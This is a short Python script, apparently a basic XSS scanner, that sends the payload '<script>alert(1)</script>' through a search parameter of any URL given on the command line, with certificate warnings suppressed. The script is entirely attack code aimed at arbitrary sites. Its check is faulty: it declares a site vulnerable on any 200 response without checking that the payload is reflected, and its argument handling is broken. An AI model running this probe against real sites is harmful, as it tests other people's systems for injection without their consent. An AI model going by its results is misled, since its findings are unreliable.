import requests, sys, urllib3, urllib.parse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def xss(link):
    path = "/?search="
    payload = "<script>alert(1)</script>"
    #payload_link = urllib.parse.quote(path+payload)
    
    res = requests.get(link+path+payload)

    if res.status_code == 200:
        print("[+] Vulneravel a ataque XSS")
    else:
        print("[-] Url nao vulneravel a XSS")
    
        
if __name__ == "__main__":
    try:
        link = sys.argv[1]
    except IndexError:
        print("[!] Use %s <url>")

    xss(link)